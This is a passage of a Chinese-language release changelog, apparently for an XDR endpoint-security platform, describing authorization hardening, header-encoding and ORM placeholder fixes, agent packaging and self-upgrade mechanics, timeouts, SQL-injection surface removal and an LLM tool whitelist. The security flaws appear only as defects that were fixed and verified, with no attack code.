   history|intrusion-reports|trigger-forensics` 只要换 id 就能读别单位的进程、外联、
   取证报告；`trigger-forensics` 甚至能给别人的机器下发扫描指令。
   → 新增归属校验，越权统一按"不存在"返回而非 403：
   403 等于告诉调用者 id 有效、只是无权，可用于枚举探测。
   判定口径与 `DataScope.sqlCondition()` 严格一致（三/四级容忍 NULL/空串/`-`），
   否则会出现"列表能看到、点详情说没有"。

3. **同一类缺陷在基线/合规侧同样存在（本轮一并收口）**：
   只修资产与告警等于把同样的洞留着。补齐范围：
   - `BaselineService`：`startLearning` / `learnFromHistory` / `importBaseline` / `compare` /
     `getLearningProgress` / `getActiveTypes` / `listDiffs` / `approveBaseline` / `getBaseline` /
     `getBaselineItems` / `getBaselineStats` / `addManualItem` / `copyBaseline` / `promoteToTemplate`。
     其中三处影响超出"读数据"：`copyBaseline` 用别人的标准覆盖本机基线、`promoteToTemplate`
     把某台终端的标准提升为**全网模板**（之后所有没建本地基线的机器都按它比对）、
     `startLearning` 替别的单位决定"什么算异常"。这三处都必须在写入前挡掉。
   - `ComplianceService.getResultsByAgent`：合规明细含密码策略、审计开关、补丁状态，泄露粒度等同基线。

   **判定逻辑统一到一处**：原先资产、告警各写一份归属判定，两边的三/四级容错口径已开始漂移
   （告警侧比到第三级，资产侧只比两级）。再让基线、合规各抄一份，四份实现迟早有一份写错，
   而写错的那份**不会报错**，只会安静地多给或少给数据。
   → 判定收敛到 `DataScope.allows(unit1..4)`，四处全部改调它；
   同时补上**第四级比较**（原实现都没有比到第四级，等于四级用户能看到同部门内其他小组的终端）。

   **基线/合规的归属从哪来**：这两个服务的库内没有可用的单位列
   （`baseline` 表预留了 `unit_level1..4`，但全项目**没有一处写入**，恒为 NULL——
   这也解释了"按所属单位筛选基线永远返回空"这个长期现象）。
   因此新增 `common/datascope/AssetOwnershipGuard`：回查 asset-service 的内部
   `owner/{agentId}` 接口取权威归属，缓存 5 分钟（空结果 30 秒，避免刚注册的探针被压 5 分钟）。
   归属未知时（asset 抖动 / 探针刚注册未登记）**放行**：若按越权拒绝，
   asset 抖动一次会让基线页对全部非管理员变成空白，而学习与成稿是后台流程，用户会以为数据丢了。
   取舍理由与 `DataScope.current()` 无头时返回不限制同源，已写在类注释里。

   **连带修好一个失效筛选项**：基线列表的"所属单位/责任人"筛选原先拼的是恒为 NULL 的表列，
   任何输入都返回空。现改为按已解析的归属在内存中筛选，并把归属回填到返回值上，
   前端「所属单位」「责任人」两列终于有值。

4. **统计与导出绕过裁剪**：
   `AssetService.getStats()` 用 `selectCount(null)` 统计全库；`listForExport()` 传 `ids`
   时直接 `in(id, ids)` 而不套 `applyDataScope`，等于给了一条"知道 id 就能导出任意单位台账"
   的旁路——导出的表格比页面上看到的更多，是最难察觉的泄露。

5. **中文单位名经请求头传递后不可用（做接口级验证时才发现）**：

   前面四项改完后开始跑端到端，结果所有带中文单位的请求都返回"不存在"。
   根因不在判定逻辑，而在**数据搬运**：

   HTTP 请求头只允许可见 ASCII，而单位名是中文（线上实测 `某集团公司` / `某数科公司`）。
   原实现把 JWT 里的中文**原样**写进 `X-User-Unit1`：
   ```
   网关（Netty 按 UTF-8 字节写出） → Tomcat 按 ISO-8859-1 解码 → "æŸæé›†å¢å¬å¸"
   ```
   `DataScope.allows()` 拿这串乱码去比库里的真值，恒不相等。
   后果不是"看不到某些数据"，而是**所有非管理员用户整页空白**——
   这比越权更容易被当成"升级把系统搞坏了"。

   为什么不能靠配置解决：`server.tomcat.relaxed-query-chars` 只作用于 URL 查询串，
   不管请求头；请求头编码是 Servlet 规范的固定行为，没有开关可调。只能自己编码。

   修复：
   - 新增 `common/datascope/DataScopeHeaders`：`encode` 做 UTF-8 百分号编码，
     `decode` 还原。写入侧（网关）、读取侧（`DataScope.current()`）、
     透传侧（`DataScopeHeaderInterceptor`）全部经过它，不再有裸露的 `getHeader("X-User-Unit*")`。
   - **纯 ASCII 走快速路径原样透传**：升级前后对 ASCII 单位名、用户名、角色名的行为完全一致，
     改为编码只影响真正需要它的中文值，不制造新的不兼容。
   - **不用 `URLDecoder` 解码**：它把 `+` 还原成空格，而 `+` 是合法的头字符。
     纯 ASCII 单位名如 `A+B公司` 走快速路径原样透传，用 `URLDecoder` 会被静默改成 `A B公司`。
     因此编码后把 `+` 归一为 `%20`，解码只认 `%XX`、不碰 `+`。
     这条有专门的用例守着（`A+B公司` 往返必须等值）。
   - **网关的编码实现是刻意的重复**：网关是 WebFlux 应用，不能依赖 common
     （common 带 `spring-boot-starter-web`，会让 Spring Cloud Gateway 因 MVC 在类路径上而启动失败）。
     为此新增 `scripts/HeadSafeEquivalenceCheck.java`（36 项），用反射把两边实现拉到同一用例集
     逐条比对——重复实现必然有漂移风险，而漂移的症状是"某些单位名能看到、某些看不到"，且不报错。

   这个缺陷在 v2.16.0 就已存在，只是线上唯一的 admin 组织字段全为 NULL、
   走 `unrestricted()` 兜底，从未触发。**若不修，v2.16.0/v2.16.1 的组织级数据权限等于不可用。**

   **排查过程中的一个教训**：中途一度以为是缓存或判定逻辑问题，实际是
   `mvn package` 时 jar 正被运行中的进程占用，`target/*.jar` 未被重写，
   测的还是旧代码。此后改为"先 `clean` 再打包，并校验 jar 内嵌的 `common` 是否含新类"
   （`jar xf ... BOOT-INF/lib/common-*.jar` 后 `jar tf` 查类），不再凭 mtime 推断。

6. **`apply("unit_level1 = ?", args)` 让非管理员统计直接 500（只有真实请求才会暴露）**：

   上面第 1~5 项都在单测与真实 Java 判定矩阵里通过了，但**第一次用非管理员账号
   打开告警统计就 500**：
   ```
   MybatisPlusException: Please check the syntax correctness! sql not contains: "{0}"
   ```
   根因：MyBatis-Plus 的 `QueryWrapper.apply(String, Object...)` **不认 JDBC 的 `?`**，
   它按 `{0}` / `{1}` 做文本替换；参数给了但 SQL 里没有 `{0}`，直接抛异常。
   我把它当成 `PreparedStatement` 的占位符用了——这是两类完全不同的占位符。

   受影响的是 `AlertService.applyDataScope(QueryWrapper)` 与 `scopeWrapper(DataScope)`
   两处（资产侧 `AssetService` 当时已是逐级 `eq` 的写法，所以只有告警侧暴露）。
   更麻烦的是**影响是分角色的**：ADMIN 走 `unrestricted()` 不拼这段条件，
   所以管理员页面一切正常，只有非管理员必然 500。任何"用 admin 点一遍就算通过"的验证
   都发现不了它，而现场用户绝大多数是非管理员。

   修复：两处都改为逐级 `eq` + 三/四级用 `and(w -> w.eq(...).or().isNull(...).or().eq("", ...))`，
   与 `AssetService.applyDataScope` 完全同构——同一件事只保留一种写法，
   避免同一语义出现两个实现（这正是第 3 项里四份归属判定漂移的同一个病根）。
   顺带说明为什么不用 `apply("... {0} ...", args)`：能跑，但占位符风格混用会让后来者
   继续猜"这里该写 `?` 还是 `{0}`"。

   验证：重建 threat-service 后，非管理员告警统计返回 200 且 `total=13`、
   列表 `total=13`，admin 两者都是 71——**列表与统计同源**，
   证明裁剪口径一致（若两者不等，说明有一侧仍在绕过裁剪）。

   **这一步的教训**：单测覆盖不到 ORM 的占位符语义，等价实现也覆盖不到。
   v2.16.1 的接口级验证本应更早做，本地 Docker 未运行把这类缺陷一直推迟到了线上验证阶段。

7. **分发包与源码不同批：Linux 侧的安全加固一度等于没上线**

   上线后核查 Linux/麒麟探针时发现：`xdr-agent-go/` 源码 `AgentVersion = 3.1.1`
   （含本轮的注册凭证 `X-Enroll-Secret`、TLS `MinVersion`、`ca_bundle`），
   但 `dist/xdr-agent-linux.zip` 与线上 `/root/xdr/agent/xdr-agent-linux.zip`
   都是 **12-16** 打的 **3.1.0** 包，上述三项**一个都不在里面**。

   后果的隐蔽性在于：下载页有包、能下载、能安装、`--version` 有输出，
   页面上完全看不出问题。而实际装到终端上的是不含凭证与 TLS 校验的旧版——
   因为服务端按方案 A 放行未认证注册，所以"看起来一切正常"；
   一旦按计划启用 `XDR_ENROLL_SECRET` 校验，这批终端会全部注册失败。

   根因是**打包靠手工**：`build_release.py` 只覆盖 Windows（且只打包现成 exe 不编译），
   Go 侧的 zip 一直是手工 `zip` 出来的，改代码后没有人重打。

   修复：新增 `xdr-agent-go/build_release.py`，一条命令完成
   交叉编译（三架构、`CGO_ENABLED=0`、`-trimpath`）→ 打包 → 校验。
   校验不看 mtime、也不在二进制里搜版本字符串，而是三道硬证据：

   - **哈希等价**：包内二进制 sha256 必须等于本次构建产物；
   - **容器内实跑 `--version`**：取权威版本号，必须等于源码 `AgentVersion`；
   - **容器内真实解包**：解出来的 `install.sh` 与二进制必须可执行。

   第三道不是多余的。打包过程中踩到两个只在"解包后"才暴露的坑：

   - Python `zipfile` 默认 `external_attr=0` → 解出来全是 0644，
     `install.sh` 不可执行，终端上表现为 `Permission denied`；
   - 更隐蔽的是 **`create_system` 必须置 3（UNIX）**。Windows 上默认写 0（MS-DOS），
     此时 `unzip` 会**忽略** `external_attr` 里的权限位、一律按 0644 解出。
     而 `unzip -l` 显示 mode 是 0755，看起来完全正确——实测就是在这一步被误导过一次
     （zip 内列表显示 0755，解出来是 0644，`--version` 直接 Permission denied）。
     历史包由 Linux 的 `zip` 命令生成，所以从未遇到过。

   **一个反面教训**：第一版校验脚本用"在二进制里搜 `3.1.1`"判断版本，结果旧包
   **误报通过**——Go 优化后 `3.1.1` 会以纯文本散落在 `.rodata` 里的编译器生成函数名
   （`syscall.init.OnceFunc.func3.1.1`、`json.encOpts)].func3.1.1`，实测命中 5 次全是巧合）。
   一个会误报"通过"的校验比没有校验更危险，因此改为容器内实际执行取版本。

   线上已替换并验证：新包 md5 `8a10b16d99fb194b6bfa5df0b1055860`（8,423,213 B），
   原包 `53fcef3c…` 备份至 `/root/xdr/backups/agent-3.1.0-20261220-114217/`。
   走网关真实下载链路复核：`Content-Length 8423213`、下载 md5 与磁盘一致、
   解包权限 0755/0644/0600 且 `create_system=3`、`--version` 输出
   `xdr-agent-go 3.1.1 (linux/amd64)`、三项安全特征均在包内。

   **Windows 侧存在同一问题**：`comm_manager.py`（AGENT_VERSION 2.5.1）
   与 `config.py` 均为 12-19 修改，但 `dist/`、`dist-win7/` 的 exe 与线上两个 zip
   都是 12-16 的 2.5.0 构建。已于第六章第 8 条一并修复。

8. **Windows 探针包同批重建 + 国产化平台名无法下载探针**

   Windows 两条产线均重编（源码 2.5.1）：
   win10 `26,223,667 B` md5 `0aa4e0c3…`、win7 `17,534,265 B` md5 `b0cc80e7…`，
   原包备份 `/root/xdr/backups/agent-win-2.5.0-20261220-222830/`。
   包内 `config.yaml` 已含 `enroll_secret` / `verify_tls` / `ca_bundle` 三个新键，
   `agent_id` 清空未带出本机身份。

   **验证方法本身踩了一个坑，值得记下来**：新版 exe `grep X-Enroll-Secret` 是 **MISSING**，
   一度以为又打错了包。实际是 PyInstaller 把 Python 模块 zlib 压进 PYZ 归档，
   明文根本不在二进制里——用 `CArchiveReader` + `ZlibArchiveReader` 解开后，
   四个特性字符串与版本 `2.5.1` 全在。
   **grep 二进制会给出假阴性，这和第 7 条「搜版本串给出假阳性」是同一个错误的两个方向：
   拿字节当真相。** 因此给 `xdr-agent/build_release.py` 加了前置校验：
   打包前执行 exe `--version` 与源码 `AGENT_VERSION` 比对，不一致直接拒绝打包（exit 2）。

   **同时修掉一个让"麒麟版本"实际不可交付的缺陷**：
   `UpgradeService.agentFileName` 只认 `linux/win7/windows`，
   `GET /upgrades/agent/kylin/ticket` 直接返回 `{"code":400,"message":"不支持的平台: kylin"}`。
   下载页只暴露 `linux` 所以页面看不出问题，但升级包上传下拉框有 `kylin`/`uos`/`euler`，
   按任务下发（`t.platform()`）必然踩到。
   改为别名归一：`linux|kylin|uos|euler|openeuler|uniontech|deepin|neokylin|ky`
   统一映射到 `xdr-agent-linux.zip`——Go 探针是零依赖静态 ELF，按架构分发，
   与发行版无关，麒麟 V10 / 统信 UOS / openEuler 装的是同一个包。
   已验证 8 个合法平台名全部 200，非法名 `bogus` 仍正确返回 400。

**四、超时补齐（防级联雪崩）**
asset / baseline / threat 三个服务的 `RestTemplateConfig` 都是裸 `new RestTemplate()`，
连接与读**都没有上限**。下游 GC 停顿或容器假死时，调用线程会一直挂着，
线程池很快占满，一个下游故障被放大成全链路不可用。
→ 统一为连接 2s / 读 5s（insight 保持 8s，因为 `asset.beacon` 实测 3~6s，
卡 5s 会被误判成"资产服务无响应"）；均改为可配置项 `xdr.http.*-timeout-ms`。

**五、移除 SQL 文本拼接**

`AlertMapper` 的三条统计用 `${scopeCond}` 做字符串插入。当前取值只来自
`DataScope.sqlConditionNamed()`，现网是安全的，但这份安全依赖一个看不见的契约：
任何后来者换成"把请求参数拼进去"就是注入，而代码审查时 `${scopeCond}` 看起来
和普通变量没区别。改为按 `level` 逐级 `<if>` 分支、值全部走 `#{uN}` 绑定，
**彻底消除该路径的注入面**。`sqlConditionNamed()` 标记 `@Deprecated` 仅作可读规格保留。

**六、验证**

- `scripts/authz_hardening_test.py`（新增，29 项）：头透传语义、归属判定口径与 SQL 一致性、
  归属未知时的放行语义、注册凭证三态与常量时间比较，全部通过。
- `scripts/DataScopeAllowsCheck.java`（新增，19 项）：直接对**真实 Java 代码**
  `DataScope.allows()` 跑判定矩阵（含第四级比较），确认与上面的等价实现一致——
  否则等价实现只是自说自话。
- `scripts/datascope_sql_test.py`（12 项，真实 sqlite 引擎）、`scripts/datascope_test.py`（21 项）全通过。
- `scripts/auth_session_test.py`（12 项）登录态判定全通过。
- `scripts/header_encoding_test.py`（新增，36 项）：编解码规格与边界（空格、`+`、`%`、制表符、
  截断序列），以及真实 HTTP 链路——编码后的中文头必须返回 200（不再是"不存在"），
  未编码的中文头在客户端侧即无法发出（这本身证明了原方案不可行）。
- `scripts/HeadSafeEquivalenceCheck.java`（新增，36 项）：网关 `headSafe()` 与
  common `DataScopeHeaders.encode()` 逐条等价，外加"输出必须是可写入头的 ASCII"不变式。
- `scripts/scope_e2e_test.py`（新增）：走网关 → JWT → 下游 → DB 的端到端，
  自建带中文单位的非管理员账号验证「本单位可见 / 跨单位被拒 / 列表裁剪 / ADMIN 不受限」四组行为。
- 实际触发验证（本地 Docker 库 + 9 服务）：中文单位用户登录后取本单位终端基线返回 200，
  取他单位终端返回"不存在"，资产列表只含本单位数据。修复前同一请求恒为 400。
- 线上接口级验证（v2.16.1 部署后，7 项）：本单位基线 200 / 他单位"不存在"、
  资产列表与统计均裁剪到 3、告警详情越权"不存在"、告警列表与统计同为 13（admin 71）、
  监管视角按单位分布只含本单位、合规越权"不存在"、`promote` 他人基线被拒且状态分布未变。
- 探针注册端到端实测：起本地 HTTP 服务捕获请求，确认凭证头正确发送、
  `session.verify=True`、401/503 分别给出对应提示。
- 后端六模块 `mvn package` 通过；Go 探针 `GOOS=linux GOARCH=amd64` 编译通过；前端 `vue-tsc` 通过。

**七、遗留**

- **三端探针包均已重建并替换上线**（Linux Go 3.1.1 / Win10 Python 2.5.1 / Win7 Python 2.5.1），
  此前全部停留在 12-16 的旧构建，导致本轮凭证与 TLS 加固在端侧等于没上线。
  详见第六章第 7、8 条。
- 存量探针（2.3.x/2.4.x）无 `enroll_secret`，服务端启用校验后**会注册失败**。
  这是有意为之的 fail-closed，但也意味着**必须先分发新探针包再启用校验**，
  顺序反了会让所有存量终端掉线。部署步骤里按此顺序编排。
- 共享密钥模型的残留风险见第一段，需终端分发流程才能彻底解决。
- 仍无终端证书双向认证（mTLS）：当前是单向 TLS + 共享密钥，防窃听但不伪造客户端。
- Linux/麒麟探针**从未在真实麒麟或龙芯机器上运行过**，仅有 alpine 容器 e2e。
  arm64/loong64 能交叉编译出静态 ELF，但 `AF_PACKET` 抓包、`/proc/net/tcp` inode 反查、
  auditd 规则加载在麒麟内核上的行为未经验证。

## v2.15.0（2026-12-16）终端探针远程自升级（服务端下发 → 端侧替换重启 → 状态回传）

补上从 v2.13 起一直空着的探针远程升级链路。此前服务端能建升级任务、能传升级包，但没有端侧执行器，
任务永远停在 PENDING；本轮把「下发 → 下载校验 → 替换 → 重启确认 → 失败回滚」整条链路打通，
Windows（Python 2.5.0）与 Linux/麒麟（Go 3.1.0）双端实现。线上尚未部署，本轮仅本地验证。

**一、服务端：任务下发接口补齐**

- `UpgradeService.getPendingUpgrade(agentId)`：按 agentId 取待办任务，并附带升级包详情
  （platform / arch / version / fileName / fileSize / checksum / downloadPath），探针一次拿全，少一次往返。
- `UpgradeController`：`GET /tasks/pending/{agentId}` 返回任务详情；`POST /tasks/status` 支持
  agentId 参数化（同时兼容请求头），状态机 PENDING → DOWNLOADING → INSTALLING → SUCCESS/FAILED；
  `GET /packages/{id}/download` 返回 `Resource` + `Content-Disposition`，支持断点与大包流式下载。
- 网关 `JwtAuthFilter`：AGENT 令牌白名单新增上述三个接口，并补
  `/tasks/pending/{agentId}` 的 agentId 与令牌归属一致性校验（防越权拉别人的任务）。

**二、Windows 探针（Python 2.5.0）**

- 新增 `agent/upgrade/updater.py`：`pending.json` 落盘任务（崩溃后可续）、SHA-256 必须存在且校验通过、
  安装前跑新 exe `--version` 预检（拦 Win7 误推 Py3.12 包，并核对版本号）、备份 → 替换 → 重启 →
  心跳成功才回传 SUCCESS。`main.py` 注册后调度轮询 job，心跳回写版本供服务端比对。
- 替换脚本（`apply_update.bat`）经本地真实 exe 反复实测，修掉 5 个会让升级「静默失败」的坑：
  1. **正斜杠路径**：`os.path.join` 产出的 `E:/a/b.exe` 被 cmd 的 `copy` 当命令行选项解析，
     结果是「已复制 0 个文件」而替换从未发生 → 统一用 `_bat_path()` 转反斜杠。
  2. **`DETACHED_PROCESS` 起 cmd**：cmd 没有控制台，脚本里的 `ping/tasklist/findstr`
     无法初始化 stdio，批处理写完第一行就静默死掉 → 改 `CREATE_NO_WINDOW`（隐藏控制台、不弹窗）。
  3. **`find` 判活恒真**：查不到进程时 `tasklist` 输出本地化提示「信息: 没有运行的任务匹配指定标准。」，
     其中含 `exe`，`find /I "xxx.exe"` 会命中 → 永远判「还活着」，等待循环空转到超时；
     改用「空格+数字+空格」边界匹配 PID 列。
  4. **`%VAR%` 在 goto 循环里不更新**：解析期一次性替换，`echo %PID1%` 直接打印字面 `PID1`，
     判定与重试计数全错 → 全程 `setlocal enabledelayedexpansion` + `!VAR!`；
     另修 `%RETRY%>>` 被吃成句柄重定向（`1>>`）的问题。
  5. **靠 `tasklist` 按镜像名判断「新进程起来了」**：同机其他目录的同名探针会命中，
     新进程根本没起也判成功 → 改为启动凭证 `--boot-marker`，新进程拿到单实例锁后才写，
     凭证出现才算真正启动（放在锁后，避免「因已有实例而立即退出」被误判成功）。
- 等待旧进程退出时同时覆盖 PyInstaller onefile 的「引导父进程 + Python 子进程」（`_self_pids`
  按 exe 路径精确枚举），只等一个会因另一进程仍持有句柄而 copy 失败；copy 失败重试 8 次，
  绝不在替换失败时 `start` 旧 exe（否则旧版同样写启动凭证，把失败伪装成成功）。
- 失败回滚：连续 3 次拿不到启动凭证 → 回滚 `.bak` 并拉起旧版本，回传 FAILED 附原因；
  心跳已成功但状态回传失败时保留标记，下一轮 `poll` 重试（此前 `phase=confirm` 会永久卡住标记）。
- 验证：新增 `scripts/upgrade_apply_verify.py`，用真实 exe 跑两条用例全过 ——
  正常升级 16s 完成（旧进程退出 → 备份 → 首轮替换成功 → 新进程写凭证 `2.5.0|13588`）；
  坏包（假 PE）53s 触发 3 次重试后回滚并成功拉起旧版本。

**三、Linux / 麒麟探针（Go 3.1.0）**

- 新增 `upgrade.go`：`archive/zip` 解包并按 `runtime.GOARCH` 选二进制
  （`xdr-agent-linux-amd64|arm64|loong64`）、平台/架构兼容校验、SHA-256 校验、
  `upgradeState` JSON 记录（TaskID/TargetVersion/FromVersion/StartedAt）、备份回滚。
- 用 `syscall.Exec` 原地替换重启：PID 不变、systemd 归属不变，不存在「新进程没起来」的判定问题；
  `agent.lock` 为 CLOEXEC，新进程会重新加锁。
- `comm.go` 新增 `GetUpgradeTask` / `DownloadPackage` / `ReportUpgradeStatus`，
  心跳透传升级状态字段；`config.go` 增 `upgrade.check_interval`（默认 3600s）。
- 验证：`go vet` 通过；amd64/arm64/loong64 三架构编译通过；新增单测
  `TestSelectZipEntryByArch`（含三架构 zip，断言按当前 GOARCH 命中）、
  `TestUpgradeCompatibilityAndState`（平台不匹配拒绝、状态写读清）。

**四、管理端**

- 升级包上传的平台下拉补 `linux` / `win7`（原仅 windows/kylin/uos/euler），
  Linux 包按架构分发时能正确标注。

**五、无人值守弹窗开关（测试事故修复）**

- 新增 `user_info.skip_gui`（配置项）与 `XDR_NO_GUI=1`（环境变量）：缺少用户信息时不再弹
  「资产登记」tkinter 窗口。此前探针是 `console=False` 打包，任何没有用户信息的环境启动都会弹窗
  并抢焦点，批量自动化验证时会反复弹窗占满桌面（本轮验证实际发生，只能强制关机）。
  默认 `false` 保持原有交互行为，仅无人值守/自动化场景需置 `true`。

## v2.14.0（2026-12-15）终端 Agent 健壮性加固 + Linux/银河麒麟 Go 探针

按 `docs/agent_robustness_review_20261215.md` 第 1 批止血 + 第 2 批 Linux/麒麟可交付推进。
**Windows 探针继续走 Python 路线（版本 2.4.0），Linux/银河麒麟新增零依赖 Go 探针（3.0.0）。**
线上尚未部署，本轮仅本地构建与验证。

**一、Windows 探针（Python 2.4.0）：止血 6 类长期无人值守隐患**

- 通信与缓存：`CommManager` 改为线程本地 `requests.Session`；SQLite 统一
  `WAL + busy_timeout=5000 + synchronous=NORMAL`，模块级写锁 + 索引；补传缓存加
  `cache_max_mb/cache_max_rows` 上限（超限丢最旧）与磁盘余量 `cache_min_free_mb` 保护；
  `IncrementalManager` 缓存目录改用 `get_base_path()`，不再依赖工作目录。
- 外部命令：`procutil.run_text` 改 `Popen + communicate(timeout)`，超时 `taskkill /T` 杀进程树后抛
  `TimeoutExpired`；新增 `run_powershell` 统一 `-NoProfile -NonInteractive -ExecutionPolicy Bypass`；
  `wevtutil`/`schtasks`/`dpkg-query`/`net user`/`systemctl` 全部补超时；4104 游标持久化到
  `cache/event_detector_state.json`，重启不再重复告警最近 15 条。
- Win7/中文系统 6 处静默空采集：USB 改为读 `USBSTOR` 注册表（Win7 可用且含历史设备），Win8+ 再合并
  `Get-PnpDevice` 当前态；WMI 持久化优先 `Get-CimInstance`，失败降级 `wmic`；`schtasks` CSV 改按列序号 +
  `parse_csv`；`ipconfig /displaydns` 兼容中英表头；4688 缺 `CommandLine` 时按 PID 回读短命进程命令行
  （校验进程名与创建时间 ≤5s）；`platform_info` 解析 `/etc/os-release` 映射 `KYLIN/UOS/EULER/LINUX`，
  能力与各采集器状态 `{status,count,reason,updatedAt}` 随心跳上报 `capabilities`/`collectorStatus`。
- 守护与退出：`ctypes` 显式 `argtypes/restype`（`CreateMutexW`/`CloseHandle`/`GetConsoleWindow`）；
  单实例互斥量按安装目录隔离（同目录服务+手工仍互斥，测试副本不再互相挡）；注册
  `SIGTERM/SIGINT/SIGBREAK`，统一 `_cleanup()` 优雅退出；Watchdog 增加模块僵死 2 轮触发主动退出、
  内存 150MB 告警 / 300MB 连续 3 轮退出、配置哈希忽略 `agent_id/re_register` 误报；
  过滤 `None` 采集器；HostCollector 逐项降级；ProcessCollector 预热 `cpu_percent`；
  PortCollector 输出 `processName` 并降噪；新增 `--doctor` JSON 自检。
- 验证：`agent_resilience_test.py` 20/20；源码副本真实运行 70s 全部采集器 FULL 上报
  （PROCESS 560 / NETWORK 414 / SOFTWARE 90 / USB 45 / LOGIN 1）；CTRL_BREAK 优雅退出 exit 0；
  重新构建 Win10（22MB）/Win7（17MB）exe 并实跑 95s 验证注册、心跳、采集与缓存 WAL 正常；
  `xdr-agent-win.zip`（21.5MB）与 `xdr-agent-win7.zip`（16.3MB）已重新打包。

**二、Linux / 银河麒麟探针（Go 3.0.0，`xdr-agent-go/`，仅标准库零依赖）**

- 新增独立 Go 探针，交叉编译 `x86_64/arm64/loongarch64` 静态 ELF，单文件约 6.2–6.6MB；
  `install.sh` 按 `uname -m` 选架构、保留已有配置与令牌、安装 systemd 并 `--doctor` 自检；
  `xdr-agent-linux.zip`（7.9MB）含三架构二进制、unit、配置模板与 README。
- 采集与协议对齐 Python 口径：`/proc` 进程/端口（fd inode 反查进程名）、主机（cpuinfo/meminfo/mounts）、
  软件（dpkg-query/rpm 双路）、USB（sysfs + 本地历史 JSON）、登录（wtmp 二进制解析，降级 `last`）、
  AF_PACKET 原始套接字流量聚合与 DNS 53 查询解析（IPv4/IPv6、单秒 2 万包限速）、
  auditd 尾随（轮转/截断自动重开）+ 启动自动部署 `60-xdr.rules` + 9 条内置 Linux 命令规则/策略规则
  （BLOCK 命中 SIGKILL）、取证（cron/systemd/rc.local/profile.d/ld.so.preload/authorized_keys、
  可疑进程、监听端口、/tmp 文件残留、UID0/空口令、软件清单、hosts、bash_history）、
  合规（pwquality、auditd）。
- 可靠性：NDJSON 离线队列（flock + 原子 rename + 过期/行数/体积上限）、401 自动重注册重试、
  显式 `Proxy:nil` 防终端代理劫持、增量比对（FULL/INCREMENTAL，重启持久化）、单实例 `agent.lock`、
  SIGTERM 优雅退出、`--doctor` 自检、`user_info` 配置上报终端登记。
- 验证：`go vet` 通过；7 项 Go 单测在 Alpine 容器全过；容器内真实二进制对接本地后端：
  注册 → 心跳资产 `LINUX/x86_64/3.0.0 ONLINE` → PROCESS/NETWORK/HOST/TRAFFIC/DNS/INTRUSION_REPORT
  入库 → 策略 v4 应用 → 合规结果入库 → SIGTERM exit 0。

## v2.13.1（2026-12-15）智能问答模型自主取数 + 周期外联判定

纯后端改动（asset-service / insight-service 两个 jar），前端与数据库结构未动。

**一、智能问答从"7 条预置查询"改成"模型自主取数"**

接了大模型之后问答仍然很窄：规则引擎只有 7 条固定查询，"问什么"被钉死 ——
用户问"这台机器的计划任务"没有对应查询，只能答非所问，模型只负责改写措辞。

- `AgenticEngine`：给模型一张只读工具清单，它自己决定查什么。最多 3 轮、同轮可并行多个工具、
  总预算 75s；输出仍严格三节（结论 / 关键发现 / 建议动作）。
  模型不可用、超时、或一轮工具都没跑通时返回 null 回退规则引擎，并在回答里标注"本次模型未参与"。
- `ToolRegistry` / `InsightTool`：14 个只读工具（资产检索·总览·画像·明细·事件·周期外联·时间线·取证、
  告警统计·检索·详情、基线偏差、合规结果、生效策略）。可用集 = 角色声明的 Skill ∩ 用户开启的 Skill；
  **执行入口再校验一次白名单** —— 提示词可被诱导，边界不能只写在提示词里。
- 取数轮 token 给 800（只输出 tool_calls），收敛轮 3000（要写完整三节）；
  工具结果按条数收缩到 2.5KB，保证 JSON 不会被截半。
- 修四处取数层缺陷：取证报告是扁平返回、持久化项在 `persistence` 子字典、
  `cmdHistory` 是字符串列表（强转会 CCE）、`ipAddress`/`createdAt` 字段名读错。
- `AskRequest.mode`：`auto`（默认）/ `rule`（强制规则链路，排障与对比用）。

**二、能判"有没有 C2 心跳"了**

三个问题串成一条链：
- `slim()` 的字段白名单是"命中即保留、满 12 个就停"，事件字段不在表内 →
  TRAFFIC 被裁成 `{protocol:6}`、DNS 被裁成 `{}`，模型只看得到"协议号 6/17"。
  补齐 `timestamp/srcIp/dstIp/dstPort/count/sessions/querydnsname/domain` 等。
- `asset.events` 改为**先聚合再回灌**：TRAFFIC 给去重对端、端口、公网非标准端口清单；
  DNS 给域名 TOP 与确定性可疑特征（随机串 / 可疑后缀 / 单标签，附命中原因）。
  `samples` 明确标注"抽样非全量"，防止把 50 条抽样说成"只连过这几个地址"。
- 新增 `asset.beacon`：明细抽样全落在同一采集批次，天然看不出周期；单机 24h TRAFFIC 有 13 万行，
  明细也拉不动。asset-service 新增
  `GET /api/v1/assets/{agentId}/traffic-peers?hours=&minBatches=&limit=`，
  用 `JSON_TABLE` 在库内按对端聚合（`FORCE INDEX(idx_agent_type_time)`），只回几十行。
  判定写死在代码里：覆盖率≥90% + 公网 + 全程单一非标准端口 → 疑似固定周期外联，其余只报事实。
  窗口封顶 72h（168h 实测 6s，会超过下游读超时）。

**三、上线现场修的两处**

- 模型把同类 IP 缩写成 `172.217.112/114/115/118.4`，四点式 IP 正则匹配不到 → 剩下的段落被当成
  编造数字，答案正确却挂"4 个数字未溯源"并降置信度 20。`scrubNonFacts` 增加缩写整串剔除；
  提示词要求 IP 写完整四段。
- 读超时 5s → 8s：`asset.beacon` 72h 窗口要 3~6s，卡在 5s 上会被误判成"资产服务无响应"。
- 追问改按本轮实际调过的工具生成（原来固定三句，会出现"只查过外联却建议看告警等级"）；
  数字守卫豁免提问与工具参数里的数字（问 `AGENT-85CE…` 不再提示"85/3753 未溯源"）。

回归：insight_smoke 54/54、ui_test 45/45、board_test 43/43；线上真实提问 18.5s / 置信度 78。
线上升级记录见 `docs/upgrade_2026-12-15_v2.13.1.md`。

## v2.13.0（2026-12-13）流量/DNS 审计恢复、分析类页面重做、安装脚本不再闪窗

三条用户反馈，前两条是同一个链路的两端，第三条是部署体验。

**一、网络流量与 DNS 审计没有数据（服务端 + 探针）**

- 根因不在采集，在写入：`/api/v1/events` 是同步链路，`asset-service` 对每个会话先 `select`
  再 `insert/update`，一次 550 条要 1100 次往返，探针 15 秒读超时就重试、转本地缓存、
  `cache.db` 被锁丢事件；库里的 `last_updated` 停在几十分钟前，页面自然一直是空的。
  改为追加型事件（TRAFFIC/DNS）批量 `INSERT IGNORE`，200 条一批，靠
  `(agent_id, asset_type, asset_fingerprint)` 唯一键做幂等重传。实测 450 条 **0.19s** 入库。
- `getAggregatedAssetDetail` 原来把所有 `status=ACTIVE` 的记录整表拉回来再在 Java 里过滤，
  单机十几万条 TRAFFIC 白传一遍，接口 7.5s。新增 `getInventorySnapshot` 在 SQL 层排除事件类资产，
  详情接口降到 **1.8s**。
- 新增索引 `idx_agent_type_time (agent_id, asset_type, last_updated)`：最近 50 条事件查询
  **2.7s → 2ms**（原来走 `idx_agent_fp` 再 filesort 十万行）。
